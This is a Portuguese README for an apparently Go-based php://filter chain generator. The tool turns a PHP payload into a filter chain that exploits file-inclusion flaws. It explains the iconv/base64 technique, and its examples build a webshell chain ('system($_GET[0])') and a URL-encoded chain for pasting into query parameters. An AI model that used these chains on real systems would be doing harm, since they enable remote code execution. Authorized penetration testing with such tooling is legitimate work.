# php_filter_chain_generator — cadeia php://filter que materializa um payload

Gera a string `php://filter/.../resource=...` que, **ao ser lida pelo PHP** (um
`include()`, um `file_get_contents()`, um template lido sobre um parâmetro que
você controla), sintetiza uma sequência de bytes arbitrária — o seu payload —
partindo de um recurso **vazio**. É a técnica pública *"wrapwrap"* de loknop,
a mesma do gerador de referência
[`synacktiv/php_filter_chain_generator`](https://github.com/synacktiv/php_filter_chain_generator).

A ferramenta **só constrói a string**. Ela não faz requisição a lugar nenhum, não
toca em nenhum alvo e não executa nada — é um construtor de payload para
engajamento de pentest **AUTORIZADO**. O alvo e o payload vêm sempre por flag;
nada fica embutido.

## Como funciona (resumo)

O PHP permite empilhar filtros de stream num wrapper `php://filter`. Encadeando
`convert.iconv.<A>.<B>` (cada par de encodings *prepende* um byte conhecido) com
`convert.base64-decode|convert.base64-encode` (que limpa tudo que não é base64),
dá para construir, byte a byte e em ordem reversa, o base64 do payload desejado;
um `convert.base64-decode` final transforma esse base64 no payload. O coração do
algoritmo é a **tabela de conversões** (`conversions.go`): 65 entradas mapeando
cada caractere do alfabeto base64 à sequência de `iconv` que o gera. Ela foi
portada byte-a-byte do gerador de referência da Synacktiv — não é inventada.

O payload aparece no **início** do stream decodificado, seguido de um resto de
"lixo" (a semente base64 inicial). Num `include()` isso é inofensivo: o PHP para
de executar no `?>`. Por isso costuma-se terminar o payload com `?>`.

## Flags

```
-chain string       payload PHP a sintetizar (ex.: "<?php system($_GET[0]);?>")
-rawbase64 string   em vez de -chain: um base64 já pronto para testar; gera a
                    cadeia em modo debug (sem o base64-decode final)
-resource string    sufixo resource= (o recurso vazio de partida)  (default "php://temp")
-urlencode          URL-encoda a cadeia na saída (pronta para colar num parâmetro de query)
-json               emite NDJSON (contrato ../EVENTOS.md) em vez de texto
-v                  imprime a versão e sai
-h                  ajuda
```

É obrigatório informar `-chain` **ou** `-rawbase64` (não os dois). Sem nenhum dos
dois, a ferramenta imprime o uso no stderr e sai com código ≠ 0.

## Exemplos

```bash
# cadeia que injeta uma webshell simples a partir de php://temp vazio
php_filter_chain_generator -chain '<?php system($_GET[0]);?>'

# pronta para colar num parâmetro de query (ex.: ?page=<saída>)
php_filter_chain_generator -chain '<?php phpinfo();?>' -urlencode

# apontar para outro recurso de partida
php_filter_chain_generator -chain '<?php phpinfo();?>' -resource php://temp

# modo debug: testar um base64 cru (a cadeia sai sem o decode final,
# então o PHP imprime o base64 — útil para depurar a cadeia)
php_filter_chain_generator -rawbase64 PD9waHAgcGhwaW5mbygpOz8+
```

Sem `-json`, a **cadeia** vai limpa no `stdout` (dá para redirecionar/encanar) e
uma nota informativa (`[+] cadeia que gera: ... (base64: ...)`) vai no `stderr`.

## Saída `-json` (NDJSON)

Com `-json`, a saída legível some do `stdout` e cada linha é um objeto JSON
(contrato [`../EVENTOS.md`](../EVENTOS.md)):

```
{"kind":"begin","tool":"php_filter_chain_generator","v":1,"argv":["-chain","<?php phpinfo();?>","-json"],"start":"2026-12-23T17:30:00Z"}
{"kind":"chain","tool":"php_filter_chain_generator","payload":"<?php phpinfo();?>","base64":"PD9waHAgcGhwaW5mbygpOz8+","resource":"php://temp","chain":"php://filter/...","debug":false}
{"kind":"end","tool":"php_filter_chain_generator","ok":true,"count":1,"dur_ms":0}
```

- `payload` só aparece quando se usou `-chain` (no modo `-rawbase64` o payload é
  o base64 cru, então o campo é omitido).
- `chain_urlencoded` só aparece quando `-urlencode` está ligado.
- Em erro antes do trabalho, sai `begin` e depois `end` com `"ok":false` e `"err"`,
  e o processo sai com código ≠ 0.

## Validação / equivalência com a referência

O algoritmo e a tabela de conversões foram portados do
`synacktiv/php_filter_chain_generator`. A saída desta ferramenta é **idêntica
byte-a-byte** à do gerador Python oficial para o mesmo payload (mesmo
`resource=php://temp`), e a cadeia gerada, decodificada por um PHP 8 real sobre
um `php://temp` vazio, produz exatamente os bytes do payload no início do stream.

## Aviso

Ferramenta de uso **exclusivo em testes de intrusão autorizados**. Gerar a string
é seguro e local; usá-la contra um sistema sem autorização explícita é ilegal.
